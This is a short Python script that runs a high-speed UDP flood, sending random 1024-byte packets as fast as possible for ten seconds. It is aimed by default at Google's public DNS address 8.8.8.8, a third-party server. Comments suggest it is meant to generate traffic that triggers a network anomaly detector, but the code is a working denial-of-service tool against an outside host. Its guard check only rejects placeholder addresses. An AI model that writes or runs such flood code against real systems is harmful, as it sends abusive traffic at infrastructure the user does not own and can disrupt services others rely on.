import sys
import time
import socket
import random

# --- CONFIGURATION ---
TARGET_IP = "8.8.8.8"  # Use Google DNS (External IP) to force traffic through Wi-Fi card
TARGET_PORT = 8080
DURATION = 10          # Seconds
PACKET_SIZE = 1024     # Bytes (Make it large to trigger 'bytes' anomaly)

def fast_flood():
    print(f"[*] Starting High-Speed UDP Flood on {TARGET_IP} for {DURATION}s...")
    
    # 1. Create a raw UDP socket (Much faster than Scapy)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    # 2. Create a random payload (Pre-generate to save CPU time)
    # Using random bytes makes it harder to compress, ensuring full bandwidth usage
    payload = random._urandom(PACKET_SIZE)
    
    start_time = time.time()
    count = 0
    
    try:
        # 3. The Hot Loop (No overhead, just blast)
        while time.time() - start_time < DURATION:
            sock.sendto(payload, (TARGET_IP, TARGET_PORT))
            count += 1
            
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(f"[!] Error: {e}")
    finally:
        sock.close()
        
    duration_actual = time.time() - start_time
    rate = count / duration_actual
    print(f"\n[+] Flood Complete.")
    print(f"    Total Packets: {count}")
    print(f"    Speed: {rate:.2f} packets/sec")

if __name__ == "__main__":
    if "192.168" in TARGET_IP and "X" in TARGET_IP:
        print("[!] Error: Please set a valid TARGET_IP.")
    else:
        fast_flood()